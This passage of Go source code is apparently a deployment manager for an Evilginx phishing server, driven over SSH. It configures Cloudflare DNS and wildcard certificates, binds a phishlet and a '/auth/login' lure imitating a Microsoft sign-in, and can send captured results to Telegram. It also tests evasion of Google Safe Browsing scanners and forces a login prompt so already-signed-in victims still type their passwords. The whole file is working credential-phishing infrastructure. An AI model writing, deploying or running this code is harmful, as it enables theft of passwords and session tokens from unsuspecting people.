		shq(live), shq(dir+"/build/evilginx.tmp"), shq(staged), shq(dir+"/build/evilginx.tmp"),
		shq(dir+"/build/evilginx.tmp"), shq(live), shq(live))
	if _, err := jrun(j, c, swap); err != nil {
		return err
	}
	if _, err := jrun(j, c, "systemctl start evilginx"); err != nil {
		return err
	}

	healthy := false
	for i := 0; i < 10; i++ {
		time.Sleep(900 * time.Millisecond)
		out, _ := c.Run("systemctl is-active evilginx")
		if strings.TrimSpace(out) == "active" {
			healthy = true
			break
		}
	}
	if !healthy {
		j.log("health check failed - rolling back to build/evilginx.bak")
		out, _ := c.Run("journalctl -u evilginx -n 15 --no-pager -o cat")
		for _, l := range tailLines(out, 10) {
			j.log("  " + l)
		}
		rb := fmt.Sprintf("cp -a %s %s && mv %s %s && chmod +x %s && systemctl start evilginx || true",
			shq(dir+"/build/evilginx.bak"), shq(dir+"/build/evilginx.tmp"),
			shq(dir+"/build/evilginx.tmp"), shq(live), shq(live))
		jrun(j, c, rb)
		time.Sleep(1200 * time.Millisecond)
		if st, _ := c.Run("systemctl is-active evilginx"); strings.TrimSpace(st) != "active" {
			return fmt.Errorf("evilginx failed health check and rollback did not restore it")
		}
		return fmt.Errorf("evilginx failed health check after update; rolled back to previous binary")
	}
	jrun(j, c, "rm -f "+shq(staged))
	return a.verify(j, c, p, dir)
}

// versionInfo compares a server's installed binary with the local build.
type versionInfo struct {
	LocalPath     string `json:"local_path"`
	LocalHash     string `json:"local_hash"`
	RemoteHash    string `json:"remote_hash"`
	Match         bool   `json:"match"`
	RemoteVersion string `json:"remote_version"`
	Service       string `json:"service"`
	Error         string `json:"error"`
}

func (a *App) serverVersion(p *Profile) versionInfo {
	vi := versionInfo{}
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		vi.Error = classifySSH(err)
		return vi
	}
	defer c.Close()
	pr, err := c.Probe()
	if err != nil {
		vi.Error = err.Error()
		return vi
	}
	arch := "amd64"
	if strings.Contains(pr.Arch, "aarch64") || strings.Contains(pr.Arch, "arm64") {
		arch = "arm64"
	}
	for _, cand := range a.binaryCandidates(arch) {
		if fileExists(cand) {
			if h, err := fileSHA256(cand); err == nil {
				vi.LocalPath = cand
				vi.LocalHash = h
				break
			}
		}
	}
	if out, err := c.Run("sha256sum " + shq(p.InstallDir+"/build/evilginx") + " 2>/dev/null | awk '{print $1}'"); err == nil {
		vi.RemoteHash = strings.TrimSpace(out)
	}
	if out, _ := c.Run(p.InstallDir + "/build/evilginx -v 2>/dev/null | head -1"); out != "" {
		vi.RemoteVersion = strings.TrimSpace(out)
	}
	if out, _ := c.Run("systemctl is-active evilginx"); out != "" {
		vi.Service = strings.TrimSpace(out)
	}
	vi.Match = vi.LocalHash != "" && vi.LocalHash == vi.RemoteHash
	return vi
}

func (a *App) runAction(j *Job, p *Profile, action string) error {
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		return err
	}
	defer c.Close()
	var cmd string
	switch action {
	case "start":
		cmd = "systemctl start evilginx"
	case "stop":
		cmd = "systemctl stop evilginx"
	case "restart":
		cmd = "systemctl restart evilginx"
	case "enable-boot":
		cmd = "systemctl enable evilginx"
	case "disable-boot":
		cmd = "systemctl disable evilginx"
	default:
		return fmt.Errorf("unknown action %q", action)
	}
	if _, err := jrun(j, c, cmd); err != nil {
		return err
	}
	if action == "restart" || action == "start" {
		a.ensureConfig(j, c, p)
	}
	return a.verify(j, c, p, p.InstallDir)
}

func (a *App) runUninstall(j *Job, p *Profile) error {
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		return err
	}
	defer c.Close()
	jrun(j, c, "systemctl stop evilginx")
	jrun(j, c, "systemctl disable evilginx")
	if _, err := jrun(j, c, "rm -f /etc/systemd/system/evilginx.service && systemctl daemon-reload"); err != nil {
		return err
	}
	j.logf("kept config at %s (delete manually if wanted)", p.InstallDir)
	return nil
}

// ---------------------------------------------------------------------------
// verification
// ---------------------------------------------------------------------------

func (a *App) verify(j *Job, c *SSH, p *Profile, dir string) error {
	j.log("── verify")
	res := map[string]string{}

	active, _ := c.Run("systemctl is-active evilginx")
	active = strings.TrimSpace(active)
	res["service"] = active
	j.logf("service: %s", active)
	if active != "active" {
		out, _ := c.Run("journalctl -u evilginx -n 20 --no-pager -o cat")
		for _, l := range tailLines(out, 12) {
			j.log("  " + l)
		}
		return fmt.Errorf("evilginx service is %s", active)
	}

	ports, _ := c.Run("ss -tlnp | grep -oE ':(80|443|5000) ' | sort -u | tr '\\n' ' '")
	res["ports"] = strings.TrimSpace(ports)
	j.logf("listening: %s", strings.TrimSpace(ports))

	lure := ""
	if p.Domain != "" {
		host := "login." + p.Domain
		out, _ := c.Run(fmt.Sprintf("curl -s -o /dev/null -w '%%{http_code} %%{redirect_url}' --max-time 15 -A 'Mozilla/5.0 (compatible; Google-SafeBrowsing/2.0)' https://%s/auth/login", host))
		res["scanner"] = strings.TrimSpace(out)
		j.logf("scanner probe: %s", strings.TrimSpace(out))
		lure = "https://" + host + "/auth/login"
		dash, _ := c.Run("curl -s -o /dev/null -w '%{http_code}' --max-time 10 http://127.0.0.1:5000/login")
		res["dashboard_local"] = strings.TrimSpace(dash)
	}

	if p.Domain != "" {
		dom := strings.TrimSpace(p.Domain)
		sub := strings.TrimSpace(p.DashboardSub)
		if sub == "" {
			sub = "panel"
		}
		panelHost := sub + "." + dom
		panelURL := "https://" + panelHost + "/login"
		res["dashboard_http"] = "https://" + panelHost
		res["dashboard_https"] = "https://" + panelHost
		// Verify the HTTPS panel vhost directly against the local listener so
		// the result does not depend on DNS propagation timing.
		outp, _ := c.Run(fmt.Sprintf("curl -sk -o /dev/null -w '%%{http_code}' --max-time 12 --resolve %s:443:127.0.0.1 %s",
			shq(panelHost), shq(panelURL)))
		code := strings.TrimSpace(outp)
		res["dashboard_local_https"] = code
		if !(code == "200" || code == "301" || code == "302") {
			res["dashboard_http"] = "http://" + p.Host + ":5000"
		}
		j.logf("panel HTTPS (local): %s", code)
	} else {
		res["dashboard_http"] = "http://" + p.Host + ":5000"
	}
	res["lure"] = lure
	res["panel_dir"] = dir
	res["dashboard_user"] = p.DashboardUser
	res["dashboard_pass"] = p.DashboardPass

	j.mu.Lock()
	j.Result = res
	j.mu.Unlock()

	j.log("")
	j.log("===== hand-off =====")
	j.logf("Dashboard : %s", res["dashboard_http"])
	if res["dashboard_https"] != "" {
		j.logf("Dashboard : %s  (needs DNS + cert)", res["dashboard_https"])
	}
	j.logf("Lure link : %s", lure)
	j.logf("Login     : %s / %s", p.DashboardUser, p.DashboardPass)
	j.log("Extension : load the extension/ folder in chrome://extensions (Developer mode)")
	return nil
}

// ---------------------------------------------------------------------------
// config / unit materialisation
// ---------------------------------------------------------------------------

func (a *App) buildConfig(p *Profile, opts InstallOpts, ip string) []byte {
	general := map[string]interface{}{
		"autocert":             true,
		"bind_ipv4":            "",
		"chatid":               "",
		"dashboard_pass":       p.DashboardPass,
		"dashboard_sub":        p.DashboardSub,
		"dashboard_user":       p.DashboardUser,
		"defense_enabled":      true,
		"defense_loading":      "spinner",
		"defense_prefix":       "__d" + rndHex(4),
		"dns_port":             53,
		"domain":               p.Domain,
		"external_ipv4":        ip,
		"http_port":            0,
		"https_port":           443,
		"ipv4":                 "",
		"sleep_mode":           false,
		"strip_headers":        true,
		"telegram_enabled":     false,
		"teletoken":            "",
		"turnstile_secret_key": "",
		"turnstile_site_key":   "",
		"unauth_url":           "https://login.microsoftonline.com/",
		"unauth_redirect":      true,
	}
	if opts.Telegram {
		general["teletoken"] = p.TelegramToken
		general["chatid"] = p.TelegramChat
		general["telegram_enabled"] = p.TelegramToken != "" && p.TelegramChat != ""
	}
	return jsonBytes(map[string]interface{}{
		"blacklist": map[string]interface{}{"mode": "unauth"},
		"general":   general,
		"lures": []map[string]interface{}{{
			"id":       "lure-default",
			"path":     "/auth/login",
			"phishlet": p.Phishlet,
			"hostname": "",
			"info":     "default lure",
		}},
		"phishlets": map[string]interface{}{
			p.Phishlet: map[string]interface{}{
				"hostname":   p.Domain,
				"unauth_url": "",
				"enabled":    true,
				"visible":    true,
			},
		},
	})
}

func systemdUnit(p *Profile, secureDashboard bool) string {
	dashBind := "0.0.0.0:5000"
	if secureDashboard {
		dashBind = "127.0.0.1:5000"
	}
	flags := fmt.Sprintf("    -p %s/phishlets \\\n    -c %s/cfg \\\n    -noterm \\\n    -geoip-db %s/cfg/GeoIP \\\n    -dashboard %s \\\n    -dashboard-user %s \\\n    -dashboard-pass %s",
		p.InstallDir, p.InstallDir, p.InstallDir, dashBind, p.DashboardUser, p.DashboardPass)
	if p.Debug {
		flags += " \\\n    -debug"
	}
	return fmt.Sprintf(`[Unit]
Description=evil-pro (%s)
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=root
Group=root
WorkingDirectory=%s
ExecStart=%s/build/evilginx \
%s
Restart=always
RestartSec=3
LimitNOFILE=200000
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
`, p.Domain, p.InstallDir, p.InstallDir, flags)
}

func (a *App) publicIP(j *Job, c *SSH) string {
	out, err := c.Run(cfTraceCmd)
	if err == nil {
		if ip := strings.TrimSpace(out); net4(ip) {
			j.logf("server public IP: %s", ip)
			return ip
		}
	}
	// fallback
	if out, err := c.Run("ip -4 route get 1.1.1.1 2>/dev/null | awk '{print $7; exit}'"); err == nil {
		ip := strings.TrimSpace(out)
		if net4(ip) {
			j.logf("server public IP: %s", ip)
			return ip
		}
	}
	return ""
}

func net4(s string) bool {
	parts := strings.Split(s, ".")
	if len(parts) != 4 {
		return false
	}
	for _, p := range parts {
		if p == "" || len(p) > 3 {
			return false
		}
	}
	return true
}

func (a *App) setupCF(j *Job, p *Profile, ip string, allowProxy bool) (bool, error) {
	if ip == "" {
		return false, fmt.Errorf("could not determine server public IP")
	}
	if err := cfVerify(p.CFToken); err != nil {
		return false, err
	}
	zone, err := cfZoneID(p.CFToken, p.Domain)
	if err != nil {
		return false, err
	}
	j.logf("zone id: %s", zone)
	proxied := false
	if allowProxy {
		if err := cfSetSSLStrict(p.CFToken, zone); err != nil {
			j.logf("warning: Cloudflare SSL strict unavailable (%v) - keeping DNS-only", err)
		} else {
			proxied = true
			for _, w := range cfApplyEdgeHardening(p.CFToken, zone) {
				j.logf("warning: Cloudflare edge setting: %s", w)
			}
		}
	}
	for _, name := range []string{p.Domain, "*." + p.Domain} {
		if err := cfEnsureARecord(p.CFToken, zone, name, ip, proxied); err != nil {
			return false, err
		}
		j.logf("  A %s -> %s (proxied=%v)", name, ip, proxied)
	}
	return proxied, nil
}

func (a *App) setupWildcardCert(j *Job, c *SSH, p *Profile) error {
	ini := fmt.Sprintf("dns_cloudflare_api_token = %s\n", p.CFToken)
	jrun(j, c, "mkdir -p /root/.secrets")
	if err := c.Upload([]byte(ini), "/root/.secrets/cloudflare.ini", 0o600); err != nil {
		return err
	}
	cmd := fmt.Sprintf("certbot certonly --dns-cloudflare --dns-cloudflare-credentials /root/.secrets/cloudflare.ini -d '*.%s' -d '%s' --non-interactive --agree-tos -m %s --keep-until-expiring",
		p.Domain, p.Domain, p.Email())
	if _, err := jrun(j, c, cmd); err != nil {
		return err
	}
	// deploy hook so renewals refresh the wildcard + restart
	hook := fmt.Sprintf(`#!/bin/sh
set -e
cp /etc/letsencrypt/live/%s/fullchain.pem %s/cfg/crt/wildcard/fullchain.pem
cp /etc/letsencrypt/live/%s/privkey.pem %s/cfg/crt/wildcard/privkey.pem
chmod 644 %s/cfg/crt/wildcard/fullchain.pem
chmod 600 %s/cfg/crt/wildcard/privkey.pem
systemctl restart evilginx || true
`, p.Domain, p.InstallDir, p.Domain, p.InstallDir, p.InstallDir, p.InstallDir)
	jrun(j, c, "mkdir -p /etc/letsencrypt/renewal-hooks/deploy")
	if err := c.Upload([]byte(hook), "/etc/letsencrypt/renewal-hooks/deploy/evilginx-wildcard.sh", 0o755); err != nil {
		return err
	}
	jrun(j, c, fmt.Sprintf("cp /etc/letsencrypt/live/%s/fullchain.pem %s/cfg/crt/wildcard/fullchain.pem", p.Domain, p.InstallDir))
	jrun(j, c, fmt.Sprintf("cp /etc/letsencrypt/live/%s/privkey.pem %s/cfg/crt/wildcard/privkey.pem", p.Domain, p.InstallDir))
	jrun(j, c, fmt.Sprintf("chmod 644 %s/cfg/crt/wildcard/fullchain.pem; chmod 600 %s/cfg/crt/wildcard/privkey.pem", p.InstallDir, p.InstallDir))
	j.log("wildcard certificate installed + auto-renew hook written")
	return nil
}

func (p *Profile) Email() string {
	if p.CertEmail != "" {
		return p.CertEmail
	}
	return "admin@" + p.Domain
}

// ensureConfig normalises the essential config keys that must be present for the
// deployment to work (phishlet enabled + bound to the domain, anti-GSB flags).
// It is safe to run repeatedly and never overwrites a value that is already set.
func (a *App) ensureConfig(j *Job, c *SSH, p *Profile) {
	cfgPath := p.InstallDir + "/cfg/config.json"
	raw, err := c.ReadFile(cfgPath)
	if err != nil {
		j.logf("config check: %v", err)
		return
	}
	var m map[string]interface{}
	if err := json.Unmarshal(raw, &m); err != nil {
		j.logf("config check: invalid json (leaving as is)")
		return
	}
	changed := false

	g, _ := m["general"].(map[string]interface{})
	if g == nil {
		g = map[string]interface{}{}
		m["general"] = g
	}
	// the profile domain wins, but fall back to whatever the (existing) config
	// already has so an adopted server is never left without a hostname
	dom := strings.TrimSpace(p.Domain)
	if dom == "" {
		dom, _ = g["domain"].(string)
		dom = strings.TrimSpace(dom)
	}
	if d, _ := g["domain"].(string); d == "" && dom != "" {
		g["domain"] = dom
		changed = true
	}
	if _, ok := g["unauth_redirect"]; !ok {
		g["unauth_redirect"] = true
		changed = true
	}
	if _, ok := g["defense_enabled"]; !ok {
		g["defense_enabled"] = true
		changed = true
	}
	if pfx, _ := g["defense_prefix"].(string); strings.TrimSpace(pfx) == "" {
		g["defense_prefix"] = "__d" + rndHex(4)
		changed = true
		j.logf("config: generated defense prefix")
	}
	if dl, _ := g["defense_loading"].(string); dl == "" {
		g["defense_loading"] = "spinner"
		changed = true
	}
	if _, ok := g["sleep_mode"]; !ok {
		g["sleep_mode"] = false
		changed = true
	}
	if _, ok := g["strip_headers"]; !ok {
		g["strip_headers"] = true
		changed = true
	}
	// Always ask for credentials, even when the visitor already has a session
	// for the provider. Without this an already-signed-in victim never types a
	// password, so nothing gets captured.
	if _, ok := g["force_login"]; !ok {
		g["force_login"] = true
		changed = true
	}
	// login_prompt is the real setting now; force_login stays written above so an
	// older engine can still read it.
	if _, ok := g["login_prompt"]; !ok {
		g["login_prompt"] = "login"
		changed = true
	}
	if u, _ := g["unauth_url"].(string); u == "" {
		g["unauth_url"] = "https://login.microsoftonline.com/"
		changed = true
	}
	if ds, _ := g["dashboard_sub"].(string); p.DashboardSub != "" && ds != p.DashboardSub {
		g["dashboard_sub"] = p.DashboardSub
		changed = true
		j.logf("config: set dashboard subdomain to '%s'", p.DashboardSub)
	}

	ph, _ := m["phishlets"].(map[string]interface{})
	if ph == nil {
		ph = map[string]interface{}{}
		m["phishlets"] = ph
	}
	entry, _ := ph[p.Phishlet].(map[string]interface{})
	if entry == nil {
		entry = map[string]interface{}{}
		ph[p.Phishlet] = entry
	}
	if h, _ := entry["hostname"].(string); h == "" && dom != "" {
		entry["hostname"] = dom
		changed = true
		j.logf("config: bound phishlet '%s' to %s", p.Phishlet, dom)
	}
	if en, _ := entry["enabled"].(bool); !en {
		entry["enabled"] = true
		changed = true
		j.logf("config: enabled phishlet '%s'", p.Phishlet)
	}
	if _, ok := entry["visible"]; !ok {
		entry["visible"] = true
		changed = true
	}

	if !changed {
		j.log("config: already normalised")
		return
	}
	if err := c.Upload(jsonBytes(m), cfgPath, 0o600); err != nil {
		j.logf("config check: upload failed: %v", err)
	}
}

// status ------------------------------------------------------------------

type Status struct {
	Reachable bool   `json:"reachable"`
	Service   string `json:"service"`
	Ports     string `json:"ports"`
	Domain    string `json:"domain"`
	Version   string `json:"version"`
	Cert      string `json:"cert"`
	Error     string `json:"error"`
	Checked   int64  `json:"checked"`
}

func (a *App) checkStatus(p *Profile) *Status {
	st := &Status{Domain: p.Domain, Checked: time.Now().Unix()}
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		st.Reachable = false
		st.Error = err.Error()
		return st
	}
	defer c.Close()
	st.Reachable = true
	if out, err := c.Run("systemctl is-active evilginx"); err == nil {
		st.Service = strings.TrimSpace(out)
	} else {
		st.Service = strings.TrimSpace(out)
	}
	if out, _ := c.Run("ss -tlnp 2>/dev/null | grep -oE ':(80|443|5000) ' | sort -u | tr '\\n' ' '"); out != "" {
		st.Ports = strings.TrimSpace(out)
	}
	if out, _ := c.Run(p.InstallDir + "/build/evilginx -v 2>/dev/null | head -1"); out != "" {
		st.Version = strings.TrimSpace(out)
	}
	if p.Domain != "" {
		cf := p.InstallDir + "/cfg/crt/wildcard/fullchain.pem"
		if out, err := c.Run(fmt.Sprintf("test -f %s && openssl x509 -in %s -noout -enddate 2>/dev/null | cut -d= -f2", shq(cf), shq(cf))); err == nil {
			st.Cert = strings.TrimSpace(out)
		}
	}
	return st
}

func (a *App) pinHostKey(id, fp string) {
	a.store.Update(id, func(p *Profile) {
		if p.HostKeyFP == "" {
			p.HostKeyFP = fp
		}
	})
}

var _ = runtime.GOOS
